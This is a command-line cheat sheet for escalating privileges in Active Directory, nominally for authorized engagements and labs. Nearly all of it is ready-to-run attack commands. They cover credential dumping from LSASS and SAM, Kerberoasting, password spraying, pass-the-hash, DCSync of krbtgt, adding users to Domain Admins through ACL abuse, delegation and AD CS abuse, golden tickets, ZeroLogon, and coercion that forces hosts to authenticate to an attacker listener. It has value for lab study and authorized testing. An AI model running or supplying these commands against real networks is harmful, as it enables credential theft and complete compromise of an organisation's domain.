# Active Directory Privilege Escalation

Authorized engagements / labs (CRTP, OSCP AD, GOAD, HTB) only. Flow:
**recon → BloodHound → find a path → abuse it → escalate to Domain Admin / DA-equivalent.**

Placeholders: `DOMAIN` (corp.local), `DC_IP`, `USER`, `PASS`, `NTHASH`, `ATTACKER_IP`.

---

## 0. Toolboxes
- **Impacket** (Linux): secretsdump, GetUserSPNs, GetNPUsers, psexec, wmiexec, smbexec, ntlmrelayx, getST, dcomexec, mssqlclient.
- **NetExec (nxc)** — successor to CrackMapExec.
- **BloodHound + SharpHound / bloodhound-python** — the map.
- **Rubeus, Certify, Mimikatz, PowerView, Whisker, Certipy** — Windows/AD abuse.

---

## 1. Unauthenticated / low-info recon

```bash
# DNS / domain basics
nslookup -type=SRV _ldap._tcp.dc._msdcs.DOMAIN DC_IP
nmap -p 88,389,445,135,3268,5985 -sV DC_IP

# Null / guest session enumeration
nxc smb DC_IP -u '' -p '' --shares
nxc smb DC_IP -u 'guest' -p '' --users --rid-brute 10000
enum4linux-ng -A DC_IP
rpcclient -U "" -N DC_IP        # enumdomusers, querydominfo, enumdomgroups
ldapsearch -x -H ldap://DC_IP -b "DC=corp,DC=local"

# Anonymous LDAP user/pass policy
nxc ldap DC_IP -u '' -p '' --users
nxc smb DC_IP -u '' -p '' --pass-pol
```

## 2. With any valid credential — enumerate everything

```bash
# Users, groups, shares, sessions, password policy
nxc smb DC_IP -u USER -p PASS --users --groups --shares --sessions --pass-pol
nxc ldap DC_IP -u USER -p PASS --bloodhound -c all --dns-server DC_IP

# BloodHound collection
bloodhound-python -u USER -p PASS -d DOMAIN -ns DC_IP -c All --zip
# or on Windows:   .\SharpHound.exe -c All
# Then import the zip into BloodHound and run:
#   "Shortest paths to Domain Admins", "Find Kerberoastable", "Owned → high value"

# PowerView (Windows)
PS> Get-DomainUser -SPN | select samaccountname
PS> Get-DomainComputer | select name,operatingsystem
PS> Get-DomainGroupMember "Domain Admins"
PS> Find-InterestingDomainAcl -ResolveGUIDs
PS> Get-DomainObjectAcl -Identity USER -ResolveGUIDs
```

## 3. AS-REP Roasting  (users with "do not require preauth")

```bash
# Find + roast in one shot
impacket-GetNPUsers DOMAIN/ -usersfile users.txt -no-pass -dc-ip DC_IP
impacket-GetNPUsers DOMAIN/USER:PASS -request -dc-ip DC_IP -format hashcat
nxc ldap DC_IP -u USER -p PASS --asreproast asrep.txt
# Crack
hashcat -m 18200 asrep.txt rockyou.txt
```

## 4. Kerberoasting  (service accounts with SPNs)

```bash
impacket-GetUserSPNs DOMAIN/USER:PASS -dc-ip DC_IP -request -outputfile kerb.txt
nxc ldap DC_IP -u USER -p PASS --kerberoasting kerb.txt
# Windows / Rubeus
PS> .\Rubeus.exe kerberoast /outfile:kerb.txt /nowrap
# Crack
hashcat -m 13100 kerb.txt rockyou.txt
# Targeted Kerberoast (if you have GenericWrite over a user → set a fake SPN)
```

## 5. Password spraying (careful with lockout policy)

```bash
nxc smb DC_IP -u users.txt -p 'Season2025!' --continue-on-success
nxc smb DC_IP -u users.txt -p passwords.txt --no-bruteforce   # 1:1 user:pass
kerbrute passwordspray -d DOMAIN --dc DC_IP users.txt 'Welcome1'
# Check policy first:  nxc smb DC_IP -u USER -p PASS --pass-pol
```

## 6. Credential material: dumping & cracking

```bash
# Remote SAM / LSA / cached (local admin needed on target)
impacket-secretsdump DOMAIN/USER:PASS@TARGET_IP
nxc smb TARGET_IP -u USER -p PASS --sam --lsa --dpapi
# LSASS dump (Windows, then parse offline)
C:\> mimikatz "privilege::debug" "sekurlsa::logonpasswords" exit
C:\> rundll32 comsvcs.dll MiniDump <lsass_pid> C:\lsass.dmp full   # procdump alt
attacker$ pypykatz lsa minidump lsass.dmp
# Crack NTLM
hashcat -m 1000 ntlm.txt rockyou.txt
```

## 7. Pass-the-Hash / Pass-the-Ticket / OverPass-the-Hash

```bash
# PtH — authenticate with NT hash, no plaintext
nxc smb TARGET_IP -u USER -H NTHASH
impacket-psexec  DOMAIN/USER@TARGET_IP -hashes :NTHASH
impacket-wmiexec DOMAIN/USER@TARGET_IP -hashes :NTHASH      # quieter than psexec
evil-winrm -i TARGET_IP -u USER -H NTHASH

# OverPass-the-Hash → get a TGT from the hash
impacket-getTGT DOMAIN/USER -hashes :NTHASH
export KRB5CCNAME=USER.ccache
impacket-psexec -k -no-pass DOMAIN/USER@TARGET.DOMAIN

# Rubeus (Windows)
PS> .\Rubeus.exe asktgt /user:USER /rc4:NTHASH /ptt
PS> .\Rubeus.exe ptt /ticket:ticket.kirbi
```

## 8. DCSync  (replicate secrets — needs Replicating-Directory-Changes rights)

```bash
# Requires DS-Replication-Get-Changes(-All) — DA, or a delegated/ACL-granted account
impacket-secretsdump DOMAIN/USER:PASS@DC_IP -just-dc
impacket-secretsdump DOMAIN/USER:PASS@DC_IP -just-dc-user DOMAIN/krbtgt
# Windows
C:\> mimikatz "lsadump::dcsync /domain:DOMAIN /user:krbtgt" exit
```

## 9. ACL / object abuse (BloodHound edges)

```
GenericAll / GenericWrite / WriteDACL / WriteOwner / Owns  → escalate on the object.
```
```bash
# Force password reset (GenericAll/ForceChangePassword over a user)
net rpc password "TARGET_USER" "NewPass123!" -U DOMAIN/USER%PASS -S DC_IP
pth-net rpc password ...                         # with a hash
# PowerView equivalents
PS> Set-DomainUserPassword -Identity victim -AccountPassword (ConvertTo-SecureString 'P@ss' -AsPlainText -Force)

# Add self to a group (GenericWrite/WriteMembers over group)
net rpc group addmem "Domain Admins" USER -U DOMAIN/USER%PASS -S DC_IP
PS> Add-DomainGroupMember -Identity 'Domain Admins' -Members USER

# WriteDACL over domain → grant yourself DCSync
PS> Add-DomainObjectAcl -TargetIdentity "DC=corp,DC=local" -PrincipalIdentity USER -Rights DCSync

# Targeted Kerberoast via GenericWrite (set SPN, roast, remove SPN)
targetedKerberoast.py -d DOMAIN -u USER -p PASS

# Shadow Credentials (GenericWrite/AddKeyCredentialLink over user/computer)
pywhisker -d DOMAIN -u USER -p PASS --target VICTIM --action add
certipy auth -pfx VICTIM.pfx -dc-ip DC_IP        # → NT hash / TGT
```

## 10. Kerberos delegation

```bash
# --- Unconstrained delegation ---  (computer can impersonate anyone who connects)
# Find: BloodHound / PowerView Get-DomainComputer -Unconstrained
# On a compromised unconstrained host: coerce a DC to auth, capture its TGT.
PS> .\Rubeus.exe monitor /interval:5
PS> .\Rubeus.exe asktgt /user:DC$ ... /ptt     # then DCSync
# Coerce with PetitPotam / printerbug / Coercer.

# --- Constrained delegation ---  (S4U2Self + S4U2Proxy to an allowed SPN)
impacket-findDelegation DOMAIN/USER:PASS -dc-ip DC_IP
impacket-getST -spn cifs/target.DOMAIN -impersonate Administrator DOMAIN/SVC -hashes :NTHASH
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass target.DOMAIN

# --- Resource-Based Constrained Delegation (RBCD) ---
# Need GenericWrite/WriteDACL over the TARGET computer object.
impacket-addcomputer DOMAIN/USER:PASS -computer-name 'FAKE$' -computer-pass 'Pass123'
impacket-rbcd -delegate-from 'FAKE$' -delegate-to 'TARGET$' -action write DOMAIN/USER:PASS
impacket-getST -spn cifs/TARGET.DOMAIN -impersonate Administrator 'DOMAIN/FAKE$:Pass123'
```

## 11. AD CS abuse (Certipy) — often the cleanest DA path

```bash
# Find vulnerable templates
certipy find -u USER@DOMAIN -p PASS -dc-ip DC_IP -vulnerable -stdout
# ESC1: template allows SAN + client auth + low-priv enroll → request as DA
certipy req -u USER@DOMAIN -p PASS -ca CA-NAME -template VULN -upn administrator@DOMAIN -dc-ip DC_IP
certipy auth -pfx administrator.pfx -dc-ip DC_IP        # → hash / TGT
# ESC8: NTLM relay to the CA web enrollment endpoint (http)
certipy relay -target http://CA_HOST/certsrv/ -template DomainController
# Other: ESC2/3/4/6/7/9/10/11/13/15 — certipy flags each.
```

## 12. Persistence / golden & silver tickets (post-DA, lab/engagement scope)

```bash
# Golden ticket (needs krbtgt hash + domain SID)
impacket-ticketer -nthash KRBTGT_NTHASH -domain-sid S-1-5-21-... -domain DOMAIN Administrator
C:\> mimikatz "kerberos::golden /user:Administrator /domain:DOMAIN /sid:SID /krbtgt:HASH /ptt"
# Silver ticket (service NT hash — forge TGS for one service)
impacket-ticketer -nthash SERVICE_HASH -domain-sid SID -domain DOMAIN -spn cifs/HOST USER
# DSRM, AdminSDHolder, Skeleton Key, custom SSP — document & clean up per RoE.
```

## 13. ZeroLogon / known DC CVEs (destructive — test carefully)

```bash
# CVE-2020-1472 ZeroLogon — can break the DC machine account; restore after.
python3 zerologon_tester.py DC_NETBIOS DC_IP
# noPac (CVE-2021-42278/42287), PetitPotam (MS-EFSR) coercion, PrintNightmare (CVE-2021-34527).
```

## 14. Trusts / cross-domain & forest

```bash
PS> Get-DomainTrust; Get-ForestTrust
# Child→parent via SID history (inter-realm golden ticket with Enterprise Admin SID)
impacket-raiseChild DOMAIN/USER:PASS      # automates child→parent
```

---

## 15. Deeper enumeration

```bash
# Users / computers / descriptions (creds often sit in description fields)
nxc ldap DC_IP -u USER -p PASS -M get-desc-users
ldapsearch -x -H ldap://DC_IP -D 'USER@DOMAIN' -w PASS -b "DC=corp,DC=local" "(objectClass=user)" sAMAccountName description
# Pre-Windows2000 / machine accounts, AS-REP/SPN flags
nxc ldap DC_IP -u USER -p PASS --asreproast out --kerberoasting out
# MachineAccountQuota (can you add computer objects? default 10)
nxc ldap DC_IP -u USER -p PASS -M maq
# ADExplorer snapshot / ldapdomaindump
ldapdomaindump -u 'DOMAIN\USER' -p PASS DC_IP
```

## 16. gMSA & readable passwords

```bash
# Group Managed Service Accounts you can read
nxc ldap DC_IP -u USER -p PASS --gmsa
python3 gMSADumper.py -u USER -p PASS -d DOMAIN
# -> NT hash of the gMSA -> PtH / silver ticket
```

## 17. Coercion (force a victim to authenticate to you)

```bash
# combine with unconstrained delegation or ntlmrelayx
printerbug.py  'DOMAIN/USER:PASS'@TARGET LISTENER_IP           # MS-RPRN
PetitPotam.py  -u USER -p PASS -d DOMAIN LISTENER_IP TARGET    # MS-EFSR
dfscoerce.py   -u USER -p PASS -d DOMAIN LISTENER_IP TARGET    # MS-DFSNM
coercer coerce -u USER -p PASS -d DOMAIN -t TARGET -l LISTENER_IP   # tries many
```

## 18. ACL edges — quick abuse map
```
ForceChangePassword  -> net rpc password / Set-DomainUserPassword
AddMember/WriteSPN   -> add to group / targetedKerberoast
GenericWrite(user)   -> shadow creds (pywhisker) or SPN -> kerberoast
GenericWrite(computer)/WriteDACL -> RBCD (addcomputer + rbcd + getST)
WriteOwner           -> owneredit.py -> dacledit.py -> GenericAll
AddKeyCredentialLink -> shadow creds -> certipy auth -> hash/TGT
Owns/WriteDACL(domain)-> grant DCSync (dacledit / Add-DomainObjectAcl)
```

## 19. Pass-the-ticket / S4U quick reference
```bash
export KRB5CCNAME=ticket.ccache
klist                                   # inspect
impacket-getST -spn cifs/HOST.DOMAIN -impersonate Administrator DOMAIN/SVC -hashes :NTHASH  # S4U
# Rubeus (Windows)
.\Rubeus.exe asktgt /user:USER /aes256:KEY /nowrap
.\Rubeus.exe s4u /ticket:TGT /impersonateuser:Administrator /msdsspn:cifs/HOST /ptt
```
